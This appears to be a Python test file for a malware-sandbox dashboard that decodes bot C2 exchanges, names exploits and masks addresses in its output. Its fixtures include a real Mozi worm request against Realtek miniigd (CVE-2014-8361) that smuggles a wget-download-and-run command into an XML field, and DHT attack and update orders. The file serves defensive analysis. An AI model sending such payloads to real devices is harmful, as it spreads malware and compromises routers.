# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""SBX Vivarium (#4677, étape 1) — bandeau vivant du pensionnaire : restitution PAR C2 distinct (dialogue C2 décodé,
exploit nommé, commandes littérales), lien charge↔C2 (collectée / demandée non collectée), état BRUT (jamais un
score), alertes textuelles, objet vide propre, bornes, adresses masquées, route GET /pensionnaire/vivant."""
import base64
import importlib.util
import json
import os
import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
sys.path.insert(0, str(PKG.parents[1] / "common"))
from secubox_core.auth import require_lecture  # noqa: E402

from sas_banc import analyste, bandeau, conversations  # noqa: E402

_spec = importlib.util.spec_from_file_location("sas_banc_api_bandeau_4677", PKG / "api" / "main.py")
main = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(main)

ID1, ID2 = "20261211080000-0123abcd", "20261211090000-89abcdef"
# Exploit Realtek miniigd réel (Mozi) : POST /picsdesc.xml + AddPortMapping, commande cachée dans NewInternalClient.
REALTEK = (
    "POST /picsdesc.xml HTTP/1.1\r\n"
    "Host: 1.2.3.4:52869\r\n"
    'SOAPAction: "urn:schemas-upnp-org:service:WANIPConnection:1#AddPortMapping"\r\n'
    "Content-Type: text/xml\r\n\r\n"
    "<?xml version=\"1.0\"?><NewInternalClient>`cd /var/; wget http://185.244.25.171/Mozi.m; "
    "chmod +x Mozi.m; ./Mozi.m`</NewInternalClient>\r\n")
ANALYSE = {"format": "secubox-sas-banc/analyse/1", "verdict": "🦠 ver de routeurs : 300 cibles/min, 2 exploits",
           "verdict_cles": {"nature": "ver", "emoji": "🦠", "categorie": "routeur"}, "score": 98}
# Variante dont la charge est tirée d'un C2 en IPv6 (compressée, entre crochets d'URL) : jamais en clair en sortie.
REALTEK_V6 = REALTEK.replace("185.244.25.171", "[2a01:e0a:abc::1]")


def _echange_fichier(dossier: Path, nom: str, recu: str, *, recus=420, envoyes=20, mode="simulateur"):
    (dossier / "c2").mkdir(parents=True, exist_ok=True)
    e = {"format": conversations.FORMAT, "debut": "2026-12-11T08:00:05Z", "duree_ms": 1500, "port": 52869,
         "mode": mode, "reponse": "echo", "recus": recus, "envoyes": envoyes,
         "segments": [{"t_ms": 0, "sens": "recu", "octets": len(recu.encode()),
                       "donnees": base64.b64encode(recu.encode()).decode()},
                      {"t_ms": 2, "sens": "envoye", "octets": 2, "donnees": base64.b64encode(b"OK").decode()}]}
    (dossier / "c2" / nom).write_text(json.dumps(e))


def _passage(dossier: Path, *, avec_c2=True, avec_echange=True, analyse=True, secondes=None):
    dossier.mkdir(parents=True, exist_ok=True)
    r = {"id": dossier.name, "arch": "mips", "debut": "2026-12-11T08:00:00Z", "fin": "2026-12-11T08:01:30Z",
         "sha256": "a" * 64, "c2_total": 1852}
    if avec_c2:
        r["c2"] = [{"proto": "tcp", "port": 52869, "dest": "1.2.3.4", "paquets": 6, "syn": 1, "octets": 420}]
    if analyse:
        r["analyse"] = ANALYSE
    if secondes is not None:
        r["secondes_charges"] = secondes
    (dossier / "rapport.json").write_text(json.dumps(r))
    if avec_echange:
        _echange_fichier(dossier, "001-1.2.3.4_52869.echange.json", REALTEK)


# ------------------------------------------------------------------ module bandeau.py
def test_restitution_par_c2_exploit_et_commande(tmp_path):
    _passage(tmp_path / ID1)
    out = bandeau.vivant(tmp_path / ID1, ID1, "pensionnaire", depuis="2026-12-11T08:05:00Z",
                         maintenant=bandeau._instant("2026-12-11T08:01:30Z"))
    assert out["present"] is True and out["passage"] == ID1 and out["source"] == "pensionnaire"
    assert out["c2_actifs"] == 1 and out["arch"] == "mips"
    assert out["famille"] == {"nature": "ver", "emoji": "🦠", "categorie": "routeur"}  # ni verdict ni score restitués
    assert "verdict" not in out["famille"] and "score" not in out["famille"] and out.get("evolution") is None
    grp = out["c2"]
    assert len(grp) == 1 and grp[0]["port"] == 52869 and grp[0]["proto"] == "tcp"
    e = grp[0]["echanges"][0]
    assert e["requete"] == "POST /picsdesc.xml HTTP/1.1" and e["mode"] == "simulateur"
    assert e["exploit"]["id"] == "realtek-miniigd-picsdesc" and e["exploit"]["cve"] == ["CVE-2014-8361"]
    assert any("wget" in c and "Mozi.m" in c for c in e["commandes"])
    # Mozi.m est cité mais aucune secondes_charges : demandée, non collectée.
    assert grp[0]["charges"] == [{"nom": "Mozi.m", "demandee": True, "collectee": False,
                                  "statut": None, "sha256": None, "taille": None}]
    # Aucune adresse ne fuit (cible ni téléchargement).
    assert "1.2.3.4" not in json.dumps(out) and "185.244.25.171" not in json.dumps(out)


def test_lien_charge_collectee(tmp_path):
    # Dialogue qui ORDONNE Mozi.m + une seconde charge collectée (statut « tiree ») correspondante → le lien apparaît.
    sha = "b" * 64
    _passage(tmp_path / ID1, secondes=[{"port": 52869, "nom": "Mozi.m", "statut": "tiree", "taille": 98304, "sha256": sha}])
    out = bandeau.vivant(tmp_path / ID1, ID1, "pensionnaire", maintenant=0.0)
    ch = out["c2"][0]["charges"]
    assert ch == [{"nom": "Mozi.m", "demandee": True, "collectee": True, "statut": "tiree",
                   "sha256": sha, "taille": 98304}]
    assert out["charges_non_rattachees"] == []


def test_lien_charge_non_collectee(tmp_path):
    # Même dialogue, mais la charge a échoué (statut « echec ») : marquée non collectée, sans sha ni taille.
    _passage(tmp_path / ID1, secondes=[{"port": 52869, "nom": "Mozi.m", "statut": "echec", "taille": None, "sha256": None}])
    out = bandeau.vivant(tmp_path / ID1, ID1, "pensionnaire", maintenant=0.0)
    assert out["c2"][0]["charges"] == [{"nom": "Mozi.m", "demandee": True, "collectee": False,
                                        "statut": "echec", "sha256": None, "taille": None}]


def test_charge_collectee_hors_c2(tmp_path):
    # Une charge collectée que rien ne rattache à un C2 (ni nom cité, ni port) est restituée à part, marquée.
    _passage(tmp_path / ID1, secondes=[{"port": 2048, "nom": "autre.bin", "statut": "tiree", "taille": 10, "sha256": "c" * 64}])
    out = bandeau.vivant(tmp_path / ID1, ID1, "pensionnaire", maintenant=0.0)
    assert all(c["nom"] != "autre.bin" for g in out["c2"] for c in g["charges"])
    assert out["charges_non_rattachees"] == [{"nom": "autre.bin", "collectee": True, "statut": "tiree",
                                              "sha256": "c" * 64, "taille": 10}]


def test_etat_factuel_jamais_un_score(tmp_path):
    _passage(tmp_path / ID1)
    out = bandeau.vivant(tmp_path / ID1, ID1, "pensionnaire", maintenant=bandeau._instant("2026-12-11T08:01:30Z"))
    assert out["etat"] == {"vivant": True, "c2_actifs": 1, "echanges_etablis": 1, "echange_etabli": True, "fraicheur_s": 0}
    # Aucun score, verdict, gravité ou niveau de risque calculé nulle part dans l'objet.
    texte = json.dumps(out)
    for interdit in ("score", "gravite", "verdict", "risque", "/100"):
        assert interdit not in texte, interdit
    # État brut sans C2 : éteint, fraîcheur brute conservée.
    assert bandeau.etat(0, 0, 745) == {"vivant": False, "c2_actifs": 0, "echanges_etablis": 0,
                                       "echange_etabli": False, "fraicheur_s": 745}


def test_flux_alertes_horodate_sans_gravite(tmp_path):
    _passage(tmp_path / ID1)
    out = bandeau.vivant(tmp_path / ID1, ID1, "pensionnaire", maintenant=bandeau._instant("2026-12-11T08:01:30Z"))
    types = [a["type"] for a in out["alertes"]]
    # Mozi est un ver P2P : une connexion sortante vers un port de service exploité est une PROPAGATION, pas un C2.
    assert "propagation" in types and "exploit" in types and "telechargement" in types
    assert "c2" not in types  # aucun contact de contrôle sans exploit dans ce passage
    assert all(a.get("t") for a in out["alertes"]) and all("gravite" not in a for a in out["alertes"])
    tel = [a for a in out["alertes"] if a["type"] == "telechargement"][0]
    assert "wget" in tel["commande"] and "185.244.25.171" not in tel["commande"]


def test_alertes_repetitions_repliees(tmp_path):
    d = tmp_path / ID1
    _passage(d, avec_echange=False)
    for i in range(4):
        _echange_fichier(d, f"{i:03d}-1.2.3.4_52869.echange.json", REALTEK)
    out = bandeau.vivant(d, ID1, "pensionnaire", maintenant=0.0)
    prop = [a for a in out["alertes"] if a["type"] == "propagation"]
    assert len(prop) == 1 and prop[0]["n"] == 4  # une seule ligne, compteur ×4


def test_ordres_dht_du_flux(tmp_path):
    d = tmp_path / ID1
    _passage(d, avec_echange=False)
    lignes = [
        {"t": "2026-12-11T08:00:05Z", "proto": "udp", "dest": "x", "raison": "ordre_dht",
         "ordre_dht": [{"tag": "atk", "valeur": "8.8.8.8:53:udp"}], "ordre_actif": True, "ordre_signe": True},
        {"t": "2026-12-11T08:00:06Z", "proto": "udp", "dest": "x", "raison": "ordre_dht",
         "ordre_dht": [{"tag": "idp", "valeur": "http://185.0.0.1/Mozi.m"}], "ordre_signe": False},
        {"t": "2026-12-11T08:00:07Z", "proto": "udp", "dest": "x", "raison": "ordre_dht",
         "ordre_dht": [{"tag": "atk", "valeur": "8.8.8.8:53:udp"}], "ordre_actif": True, "ordre_signe": True},
    ]
    (d / "flux.jsonl").write_text("\n".join(json.dumps(x) for x in lignes))
    out = bandeau.vivant(d, ID1, "pensionnaire", maintenant=0.0)
    ordres = [a for a in out["alertes"] if a["type"] == "ordre_dht"]
    atk = [a for a in ordres if a["ordre"] == "atk"]
    maj = [a for a in ordres if a["ordre"] == "maj"]
    assert len(atk) == 1 and atk[0]["n"] == 2 and atk[0]["signe"] is True  # deux atk identiques repliés
    assert "8.8.8.8" not in atk[0]["cible"]  # cible masquée
    assert len(maj) == 1 and maj[0]["signe"] is False and "185.0.0.1" not in maj[0]["url"]  # URL masquée


def test_ordre_dht_masque_nom_hote(tmp_path):
    d = tmp_path / ID1
    _passage(d, avec_echange=False)
    lignes = [
        {"t": "2026-12-11T08:00:05Z", "proto": "udp", "dest": "x", "raison": "ordre_dht",
         "ordre_dht": [{"tag": "atk", "valeur": "evil.example.com:80:syn"}], "ordre_actif": True},
        {"t": "2026-12-11T08:00:06Z", "proto": "udp", "dest": "x", "raison": "ordre_dht",
         "ordre_dht": [{"tag": "dip", "valeur": "paniquepanel.bad-host.net/x"}]},
    ]
    (d / "flux.jsonl").write_text("\n".join(json.dumps(x) for x in lignes))
    out = bandeau.vivant(d, ID1, "pensionnaire", maintenant=0.0)
    ordres = [a for a in out["alertes"] if a["type"] == "ordre_dht"]
    atk = [a for a in ordres if a["ordre"] == "atk"][0]
    maj = [a for a in ordres if a["ordre"] == "maj"][0]
    assert "example.com" not in atk["cible"] and "<hote>" in atk["cible"]  # nom d'hôte masqué
    assert "bad-host.net" not in maj["url"]  # URL sans schéma : hôte masqué aussi


def test_borne_vingt_echanges(tmp_path):
    d = tmp_path / ID1
    _passage(d, avec_echange=False)
    for i in range(bandeau.ECHANGES_MAX + 10):
        _echange_fichier(d, f"{i:03d}-1.2.3.{i}_52869.echange.json", REALTEK)
    out = bandeau.vivant(d, ID1, "dernier", maintenant=0.0)
    assert out["echanges_total"] == bandeau.ECHANGES_MAX
    assert sum(len(g["echanges"]) for g in out["c2"]) == bandeau.ECHANGES_MAX


def test_vide_sans_rapport(tmp_path):
    out = bandeau.vivant(tmp_path / ID1, ID1, "pensionnaire")
    assert out["present"] is False and out["passage"] == ID1


def test_lien_symbolique_echange_refuse(tmp_path):
    d = tmp_path / ID1
    _passage(d, avec_echange=False)
    (d / "c2").mkdir(parents=True, exist_ok=True)
    vrai = tmp_path / "ailleurs.json"
    vrai.write_text(json.dumps({"format": conversations.FORMAT, "segments": []}))
    os.symlink(vrai, d / "c2" / "001-1.2.3.4_52869.echange.json")
    groupes, _ = bandeau.groupes_c2(d, bandeau.analyste.charger_kb(), None)
    assert groupes == []


def test_signature_inconnue_pas_devinee(tmp_path):
    d = tmp_path / ID1
    _passage(d, avec_echange=False)
    _echange_fichier(d, "001-1.2.3.4_52869.echange.json", "GET /inconnu-xyz HTTP/1.1\r\nHost: 1.2.3.4\r\n\r\n")
    out = bandeau.vivant(d, ID1, "dernier", maintenant=0.0)
    e = out["c2"][0]["echanges"][0]
    assert e["exploit"] is None and e["requete"] == "GET /inconnu-xyz HTTP/1.1"


def test_exploit_sans_champ_confiance(tmp_path):
    # Posture sans score : le dict exploit ne porte PAS « confiance » (trop proche d'une note).
    _passage(tmp_path / ID1)
    out = bandeau.vivant(tmp_path / ID1, ID1, "pensionnaire", maintenant=0.0)
    ex = out["c2"][0]["echanges"][0]["exploit"]
    assert "confiance" not in ex and set(ex) == {"id", "nom", "emoji", "cve", "categorie", "nature"}
    assert "confiance" not in json.dumps(out)


IPV6 = ["fe80::1", "::1", "2a01:e0a:abc::1", "2a01:e0a:1:2:3:4:5:6", "fe80::1%eth0"]


@pytest.mark.parametrize("masque", [analyste.masquer, main.masquer])
def test_masquage_ipv6_toutes_formes(masque):
    # Toutes les formes IPv6 (compressées, zone, entre crochets d'URL) sont masquées — module ET route.
    for ip in IPV6:
        out = masque("wget http://[%s]/Mozi.m dest=%s end" % (ip, ip))
        assert ip not in out and "<ip>" in out, ip
    assert "2a01::1" not in masque("http://[2a01::1]:8080/x")        # forme bracketée avec port
    # Anti-régression : un mot hex sans « :: », un sha, une heure et un « std::string » ne sont PAS altérés.
    assert masque("deadbeef cafe f00d") == "deadbeef cafe f00d"
    assert masque("a" * 64) == "a" * 64
    assert masque("12:34:56") == "12:34:56"
    assert "std::string" in masque("appel std::string ok")


# ------------------------------------------------------------------ route GET /pensionnaire/vivant
@pytest.fixture
def api(tmp_path, monkeypatch):
    monkeypatch.setattr(main, "PASSAGES", tmp_path / "passages")
    monkeypatch.setattr(main, "PROPOSITIONS", tmp_path / "propositions.jsonl")
    monkeypatch.setattr(main, "PENSIONNAIRE", tmp_path / "pensionnaire.json")
    (tmp_path / "passages").mkdir()
    main.app.dependency_overrides[require_lecture] = lambda: {"sub": "lecteur"}
    yield TestClient(main.app), tmp_path
    main.app.dependency_overrides.clear()


def test_route_gardee_en_lecture():
    gardes = {r.path: [d.call for d in r.dependant.dependencies] for r in main.app.routes if hasattr(r, "dependant")}
    assert require_lecture in gardes["/pensionnaire/vivant"]
    meth = [r.methods for r in main.app.routes if getattr(r, "path", "") == "/pensionnaire/vivant"]
    assert meth and meth[0] == {"GET"}


def test_route_vide_sans_c2(api):
    c, _ = api
    assert c.get("/pensionnaire/vivant").json() == {"present": False, "source": None, "passage": None}


def test_route_pensionnaire_prioritaire(api):
    c, tmp = api
    _passage(tmp / "passages" / ID1)
    _passage(tmp / "passages" / ID2)
    (tmp / "propositions.jsonl").write_text(json.dumps({"t": "t", "passage": ID2, "c2": [], "arme": True}) + "\n")
    (tmp / "pensionnaire.json").write_text(json.dumps({"passage": ID1, "depuis": "2026-12-11T08:05:00Z"}))
    j = c.get("/pensionnaire/vivant").json()
    assert j["present"] is True and j["source"] == "pensionnaire" and j["passage"] == ID1


def test_route_repli_dernier_c2_vivant(api):
    c, tmp = api
    _passage(tmp / "passages" / ID2,
             secondes=[{"port": 52869, "nom": "Mozi.m", "statut": "tiree", "taille": 98304, "sha256": "d" * 64}])
    (tmp / "propositions.jsonl").write_text(json.dumps({"t": "t", "passage": ID2, "c2": ["tcp/52869"],
                                                        "arme": False}) + "\n")
    j = c.get("/pensionnaire/vivant").json()
    assert j["present"] is True and j["source"] == "dernier" and j["passage"] == ID2
    assert "1.2.3.4" not in json.dumps(j) and "185.244.25.171" not in json.dumps(j)
    g = j["c2"][0]
    assert g["echanges"][0]["exploit"]["cve"] == ["CVE-2014-8361"]
    assert g["charges"][0]["collectee"] is True and g["charges"][0]["nom"] == "Mozi.m"


def test_route_masque_ipv6_du_c2(api):
    # Charge tirée d'un C2 IPv6 compressé entre crochets : l'adresse ne fuit JAMAIS en clair dans la sortie de la route.
    c, tmp = api
    d = tmp / "passages" / ID1
    _passage(d, avec_echange=False)
    _echange_fichier(d, "001-1.2.3.4_52869.echange.json", REALTEK_V6)
    (tmp / "pensionnaire.json").write_text(json.dumps({"passage": ID1, "depuis": "2026-12-11T08:05:00Z"}))
    texte = json.dumps(c.get("/pensionnaire/vivant").json())
    assert "2a01:e0a:abc::1" not in texte and "2a01" not in texte and "<ip>" in texte


def test_commande_lue_dans_le_bin_quand_l_extrait_est_coupe(tmp_path):
    """L'echange.json ne garde qu'un extrait (512 octets) qui coupe NewInternalClient : le .bin complet prime."""
    d = tmp_path / ID1
    _passage(d, avec_echange=False)
    complet = REALTEK.encode()
    _echange_fichier(d, "001-1.2.3.4_52869.echange.json", REALTEK[:120])   # extrait coupé avant la commande
    (d / "c2" / "001-1.2.3.4_52869.bin").write_bytes(complet)
    out = bandeau.vivant(d, ID1, "pensionnaire")
    cmds = [c for g in out["c2"] for e in g["echanges"] for c in e["commandes"]]
    assert any("wget" in c for c in cmds), cmds
    assert "185.244.25.171" not in json.dumps(out)


def test_c2_actifs_compte_les_c2_du_puits_pas_les_contacts(tmp_path):
    d = tmp_path / ID1
    _passage(d)
    r = json.loads((d / "rapport.json").read_text())
    r["contacts"] = [{"proto": "tcp", "port": 23, "dest": f"9.9.{i // 250}.{i % 250}", "paquets": 3, "syn": 1,
                      "octets": 10} for i in range(500)]
    (d / "rapport.json").write_text(json.dumps(r))
    out = bandeau.vivant(d, ID1, "pensionnaire")
    assert out["c2_actifs"] == 1 and out["etat"]["c2_actifs"] == 1


def test_adhesion_stats_pairs_et_maitre(tmp_path):
    # #4666 Partie B : flux.jsonl avec requêtes DHT relayées (adhésion) + ordres reçus de la vraie DHT.
    d = tmp_path
    lignes = [
        {"proto": "udp", "krpc": "q_get_peers", "verdict": "relaye", "raison": "dht_q_get_peers_adhesion",
         "dest": "<hote>:6881"},
        {"proto": "udp", "krpc": "q_find_node", "verdict": "relaye", "raison": "dht_q_find_node_adhesion",
         "dest": "<hote>:51413"},
        {"proto": "udp", "krpc": "q_get_peers", "verdict": "relaye", "raison": "dht_q_get_peers_adhesion",
         "dest": "<hote>:6881"},  # même port : un seul pair distinct de plus
        {"proto": "udp", "verdict": "puits", "raison": "ordre_dht", "t": "2026-12-13T07:00:00Z",
         "ordre_dht": [{"tag": "atk", "valeur": "x"}]},
        {"proto": "udp", "verdict": "puits", "raison": "ordre_dht", "t": "2026-12-13T07:05:00Z",
         "ordre_dht": [{"tag": "ss", "valeur": "y"}]},
    ]
    (d / "flux.jsonl").write_text("\n".join(json.dumps(x) for x in lignes) + "\n")
    s = bandeau._adhesion_stats(d)
    assert s is not None
    assert s["requetes"] == 3
    assert s["par_type"] == {"get_peers": 2, "find_node": 1}
    assert s["pairs"] == 2  # ports distincts 6881 et 51413
    assert s["ordres"] == 2 and s["ordres_par_type"]["atk"] == 1 and s["ordres_par_type"]["config"] == 1
    assert s["dernier_ordre"] == "2026-12-13T07:05:00Z"


def test_adhesion_stats_aucune_adhesion(tmp_path):
    (tmp_path / "flux.jsonl").write_text(json.dumps({"proto": "udp", "raison": "dht_q_ping"}) + "\n")
    assert bandeau._adhesion_stats(tmp_path) is None


def test_apercu_binaire_quand_pas_une_requete_http():
    # Balise binaire d'un bot (« XOR\0 » sur 25565) : l'échange n'est plus affiché « — ».
    assert bandeau._apercu("XOR\x00") == "XOR\\x00"
    assert bandeau._apercu("") is None
    e = {"format": conversations.FORMAT, "mode": "simulateur", "recus": 4, "envoyes": 0,
         "segments": [{"sens": "recu", "donnees": base64.b64encode(b"XOR\x00").decode()}]}
    x = bandeau._echange("001-85.11.167.109_25565.echange.json", e, {})
    assert x is not None and x["requete"] is None and x["apercu"] == "XOR\\x00"


# --------------------------------------------------------- passage CHOISI dans la page + origine du passage
def test_route_suit_le_passage_choisi_et_donne_son_origine(api):
    c, tmp = api
    _passage(tmp / "passages" / ID1)
    _passage(tmp / "passages" / ID2)
    r = json.loads((tmp / "passages" / ID2 / "rapport.json").read_text())
    r["rejeu"] = {"session": "20261212T071240Z-d9814d77af35", "decor": "m68k", "etapes": 22,
                  "chaine": ["20261212T071240Z-d9814d77af35", "20261212T075309Z-e302a6ca4931"]}
    (tmp / "passages" / ID2 / "rapport.json").write_text(json.dumps(r))
    (tmp / "pensionnaire.json").write_text(json.dumps({"passage": ID1, "depuis": "t"}))
    j = c.get("/pensionnaire/vivant", params={"passage": ID2}).json()
    assert j["source"] == "choisi" and j["passage"] == ID2
    assert j["origine"] == {"type": "session", "session": "20261212T071240Z-d9814d77af35", "decor": "m68k",
                            "etapes": 22, "chaine": ["20261212T071240Z-d9814d77af35",
                                                     "20261212T075309Z-e302a6ca4931"]}
    j = c.get("/pensionnaire/vivant", params={"passage": ID1}).json()  # le pensionnaire choisi reste « pensionnaire »
    assert j["source"] == "pensionnaire" and j["origine"] == {"type": "echantillon", "sha256": "a" * 64}
    assert c.get("/pensionnaire/vivant", params={"passage": "../x"}).status_code == 400
    assert c.get("/pensionnaire/vivant", params={"passage": "20261211999999-deadbeef"}).json()["present"] is False
